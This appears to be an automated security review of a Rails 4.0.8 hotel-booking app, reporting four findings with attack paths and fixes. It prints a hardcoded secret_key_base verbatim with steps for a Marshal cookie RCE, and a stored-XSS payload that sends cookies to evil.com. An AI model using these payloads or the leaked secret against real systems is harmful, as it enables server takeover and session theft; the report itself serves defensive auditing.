# Security Review — antoniobg/ByDays

**Date:** 2026-05-08  
**Scan type:** Scheduled nightly at-rest review  
**Branch:** `cursor/at-rest-security-review-e93f`  
**Stack:** Ruby on Rails 4.0.8, PostgreSQL, Cookie-based sessions (Marshal serialization)

---

## Summary

| Severity | Count |
|----------|-------|
| Critical | 1 |
| High | 3 |

---

## Findings

### 1. [CRITICAL] Hardcoded `secret_key_base` enables Remote Code Execution via cookie deserialization

**Location:** `config/initializers/secret_token.rb:12`

**Description:**  
The Rails `secret_key_base` is hardcoded as a literal hex string in source code and committed to the repository. Rails 4.0.8 uses `Marshal` serialization for session cookies by default (the `cookies_serializer` config was only introduced in Rails 4.1). Combined with the `cookie_store` session backend (`config/initializers/session_store.rb`), this means session data is serialized with `Marshal`, signed/encrypted with the known secret, and stored entirely client-side.

With the known `secret_key_base`, an attacker can craft a session cookie containing a malicious `Marshal` payload. When the Rails server processes this cookie, `Marshal.load` is called on attacker-controlled data, resulting in arbitrary Ruby code execution on the server.

**Impact:**  
Full Remote Code Execution (RCE) on the application server. An attacker can execute arbitrary system commands, read/write files, access the database, pivot to internal systems, and fully compromise the server.

**Attack path:**
1. Attacker obtains the `secret_key_base` from the public repository: `3d2b6898e166c4a6a4cc0230098aff03ddf7cf58e19e2b0a3836d7918f94262af2c7741eea4f81c0ac1a57c340b13599191fdd814fbb81cb9a3e7141b6f4220d`
2. Attacker crafts a malicious `Marshal` payload (e.g., using `ERB` or `Gem::Requirement` gadget chains) that executes a system command
3. Attacker signs/encrypts the payload using the known secret to produce a valid `_ByDays_session` cookie
4. Attacker sends an HTTP request with the crafted cookie to any endpoint
5. Rails deserializes the cookie with `Marshal.load`, triggering arbitrary code execution

**Evidence:**
- `config/initializers/secret_token.rb:12` — hardcoded `secret_key_base`
- `config/initializers/session_store.rb:3` — uses `:cookie_store`
- `Gemfile.lock` — Rails 4.0.8 (no `cookies_serializer` config, defaults to `Marshal`)
- `config/environments/production.rb:43` — `force_ssl` is commented out (cookies sent over HTTP)

**Remediation:**
- **Immediately rotate the secret**: Generate a new `secret_key_base` with `rake secret` and load it from an environment variable:
  ```ruby
  ByDays::Application.config.secret_key_base = ENV['SECRET_KEY_BASE']
  ```
- Consider the existing secret as fully compromised; rotate all credentials on any servers that used this secret.
- Upgrade Rails to a supported version (7.x+) which uses JSON cookie serialization by default and has additional hardening.
- Enable `force_ssl` in production.

---

### 2. [HIGH] Stored XSS via `javascript:` URI injection in picture URL fields

**Location:** `app/views/hotels/_room_types.html.erb:12-13`

**Description:**  
The `picture` field for hotels and room types is a user-supplied URL string stored in the database. In the room types partial, this URL is placed directly into an `<a href="...">` attribute. While ERB's `<%= %>` auto-escapes HTML entities (preventing tag injection like `<script>`), it does NOT sanitize URI schemes. An attacker can set the picture URL to `javascript:malicious_code()`, and ERB will render a valid `<a href="javascript:...">` tag. When any user clicks the link, arbitrary JavaScript executes in their browser.

**Impact:**  
Stored Cross-Site Scripting (XSS). An attacker can steal session cookies, perform actions on behalf of other users, redirect users to phishing pages, or inject malicious content. Combined with Finding #1 (known `secret_key_base`), stolen cookies could be used to forge sessions.

**Attack path:**
1. Attacker visits any hotel page and creates a new room type (no authentication required)
2. Sets the `picture` field to `javascript:fetch('https://evil.com/?c='+document.cookie)`
3. The malicious URL is saved to the database via `room_type_params` which permits `:picture`
4. When any user visits the hotel's show page, the room type renders: `<a class="pull-left" href="javascript:fetch('https://evil.com/?c='+document.cookie)">`
5. If the user clicks the room type picture link, the JavaScript executes, exfiltrating their session cookie

**Evidence:**
- `app/views/hotels/_room_types.html.erb:12` — `<a class="pull-left" href="<%= room_type.picture %>">`
- `app/views/hotels/show.html.erb:10` — `<img src="<%= @hotel.picture %>">` (img src less exploitable but also unsanitized)
- `app/controllers/room_types_controller.rb:61` — `params.require(:room_type).permit(:name, :picture, :price)`
- `app/controllers/hotels_controller.rb:46` — `params.require(:hotel).permit(:name, :description, :picture, :address)`

**Remediation:**
- Validate that `picture` URLs use only `http:` or `https:` schemes before saving:
  ```ruby
  validates :picture, format: { with: /\Ahttps?:\/\//i, message: "must be an HTTP(S) URL" }
  ```
- Use `sanitize` or `link_to` helpers which handle URI scheme validation.

---

### 3. [HIGH] Mass assignment of `total_price` allows booking rooms at arbitrary prices

**Location:** `app/controllers/bookings_controller.rb:43-44`

**Description:**  
The `booking_params` method permits `:total_price` in the strong parameters whitelist. The booking form renders `total_price` as a `readonly` HTML field, but `readonly` is a client-side-only constraint. The `create` action accepts the attacker-supplied `total_price` directly from params without server-side recalculation or validation. An attacker can modify the POST request to set `total_price` to `0`, a negative number, or any arbitrary value.

**Impact:**  
Financial fraud. An attacker can book hotel rooms for free or at drastically reduced prices. With negative prices, the system may even record credits owed to the attacker.

**Attack path:**
1. Attacker navigates to an available room through the normal booking flow
2. The `new` action calculates the correct `total_price` and renders a form with `readonly` price field
3. Attacker intercepts the POST request to `/rooms/:room_id/bookings` and modifies `booking[total_price]` to `0`
4. The `create` action calls `Booking.new(booking_params)` which includes the attacker's `total_price: 0`
5. The booking is saved with a `total_price` of `0` — the room is booked for free

**Evidence:**
- `app/controllers/bookings_controller.rb:44` — `params.require(:booking).permit(:start_date, :end_date, :customer_email, :customer_name, :total_price, :room_id)`
- `app/controllers/bookings_controller.rb:21` — `@booking = Booking.new(booking_params)` (no price recalculation)
- `app/views/bookings/new.html.erb:21` — `<%= f.number_field :total_price, class: "form-control", readonly: true %>` (client-side only)

**Remediation:**
- Remove `:total_price` from `booking_params` permitted attributes
- Recalculate the price server-side in the `create` action:
  ```ruby
  def create
    @booking = Booking.new(booking_params)
    @booking.room = @room
    @booking.total_price = @room.room_type.price * (@booking.end_date - @booking.start_date).to_i
    # ... rest of create logic
  end
  ```

---

### 4. [HIGH] Complete absence of authentication enables unrestricted CRUD on all resources

**Location:** `app/controllers/application_controller.rb:1-5`, `config/routes.rb:1-15`

**Description:**  
The application has zero authentication or authorization. All controller actions — including creating, editing, and deleting hotels, room types, and bookings — are publicly accessible to any anonymous user. The `params[:admin]` checks in views (e.g., `hotels/index.html.erb:3`, `hotels/show.html.erb:3`) only control UI element visibility; the underlying routes and controller actions remain fully accessible. An attacker can directly issue HTTP requests to any destructive endpoint.

**Impact:**  
Complete data integrity compromise. Any anonymous attacker can delete all hotels and their associated room types and rooms (via `dependent: :destroy`), cancel any customer's booking, modify hotel information, or create fraudulent entries. There is no audit trail of who performed these actions.

**Attack path:**
1. Attacker sends `DELETE /hotels/1` — deletes the hotel and all its room types and rooms (cascading destroy)
2. Attacker sends `DELETE /bookings/1` — cancels another customer's booking with no ownership verification
3. Attacker sends `PUT /hotels/1` with modified data — defaces hotel information
4. Attacker enumerates booking IDs (`GET /bookings/1`, `/bookings/2`, etc.) to access any customer's personal information (name, email, booking details)

**Evidence:**
- `app/controllers/application_controller.rb` — only CSRF protection, no `before_action` for authentication
- `app/controllers/hotels_controller.rb:41-43` — `destroy` action with no auth check
- `app/controllers/bookings_controller.rb:36-39` — `destroy` action uses `Booking.find(params[:id])` with no ownership check
- `app/views/hotels/index.html.erb:3` — `if params[:admin]` is UI-only, not a security control

**Remediation:**
- Implement authentication (e.g., Devise gem) with user accounts and sessions
- Add authorization checks (e.g., Pundit or CanCanCan) to restrict destructive operations to admin users
- Scope booking access to the authenticated user's own bookings
